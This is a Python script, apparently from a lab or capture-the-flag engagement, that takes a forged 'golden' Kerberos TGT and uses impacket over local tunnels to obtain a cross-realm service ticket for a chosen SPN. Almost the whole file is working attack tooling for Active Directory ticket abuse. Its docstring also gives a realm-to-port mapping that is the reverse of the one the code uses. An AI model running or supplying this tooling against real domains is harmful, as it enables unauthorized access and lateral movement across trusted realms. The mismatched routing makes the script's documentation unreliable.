#!/usr/bin/env python3
"""Request a cross-realm service ticket from a golden TGT ccache via local KDC tunnels.

Usage: krb_chain.py <tgt.ccache> <spn> <out.ccache> [domain]

Routes (domain -> local tunnel endpoint):
  creek.cypher.local -> 127.0.0.1:1451
  cypher.local       -> 127.0.0.1:1450
"""
import sys
import socket
import struct

from impacket.krb5 import kerberosv5, constants
from impacket.krb5.ccache import CCache
from impacket.krb5.types import Principal
from impacket.krb5.asn1 import KRB_ERROR
from impacket.krb5.kerberosv5 import KerberosError
from pyasn1.codec.der import decoder

ROUTES = {
    'CREEK.CYPHER.LOCAL': ('127.0.0.1', 1450),
    'CYPHER.LOCAL': ('127.0.0.1', 1451),
}


def patched_sendReceive(data, host, kdcHost, port=88):
    realm = (host or '').upper().rstrip('.')
    if ':' in realm:
        realm = realm.split(':')[0]
    route = ROUTES.get(realm)
    if route is None:
        raise socket.error('no KDC route for realm %r (host=%r kdcHost=%r)' % (realm, host, kdcHost))
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(20)
    s.connect(route)
    s.sendall(struct.pack('!i', len(data)) + data)
    hdr = b''
    while len(hdr) < 4:
        chunk = s.recv(4 - len(hdr))
        if not chunk:
            raise socket.error('KDC closed before length')
        hdr += chunk
    recvDataLen = struct.unpack('!i', hdr)[0]
    r = b''
    while len(r) < recvDataLen:
        chunk = s.recv(recvDataLen - len(r))
        if not chunk:
            break
        r += chunk
    s.close()
    try:
        krbError = KerberosError(packet=decoder.decode(r, asn1Spec=KRB_ERROR())[0])
    except Exception:
        return r
    if krbError.getErrorCode() != constants.ErrorCodes.KDC_ERR_PREAUTH_REQUIRED.value:
        raise krbError
    return r


def main():
    if len(sys.argv) < 4:
        print(__doc__)
        return 2
    tgt_path, spn, out_path = sys.argv[1], sys.argv[2], sys.argv[3]
    domain = sys.argv[4] if len(sys.argv) > 4 else 'creek.cypher.local'

    kerberosv5.sendReceive = patched_sendReceive

    cc = CCache.loadFile(tgt_path)
    if cc is None:
        print('cannot load', tgt_path)
        return 1
    print('ccache principal:', cc.principal.prettyPrint().decode(errors='replace'))
    for c in cc.credentials:
        print('  cred:', c['server'].prettyPrint().decode(errors='replace'),
              '<-', c['client'].prettyPrint().decode(errors='replace'))

    creds = cc.getCredential('krbtgt/%s@%s' % (domain.upper(), domain.upper()))
    if creds is None:
        for c in cc.credentials:
            if c['server'].prettyPrint().upper().startswith(b'KRBTGT/'):
                creds = c
                break
    if creds is None:
        print('no krbtgt credential in ccache')
        return 1

    TGT = creds.toTGT()
    tgt, cipher, sessionKey = TGT['KDC_REP'], TGT['cipher'], TGT['sessionKey']

    serverName = Principal(spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
    tgs, cipher2, oldSessionKey, newSessionKey = kerberosv5.getKerberosTGS(
        serverName, domain, None, tgt, cipher, sessionKey)

    out = CCache()
    out.fromTGS(tgs, oldSessionKey, newSessionKey)
    out.saveFile(out_path)
    print('saved', out_path)
    for c in out.credentials:
        print('  out cred:', c['server'].prettyPrint().decode(errors='replace'))
    return 0


if __name__ == '__main__':
    sys.exit(main())
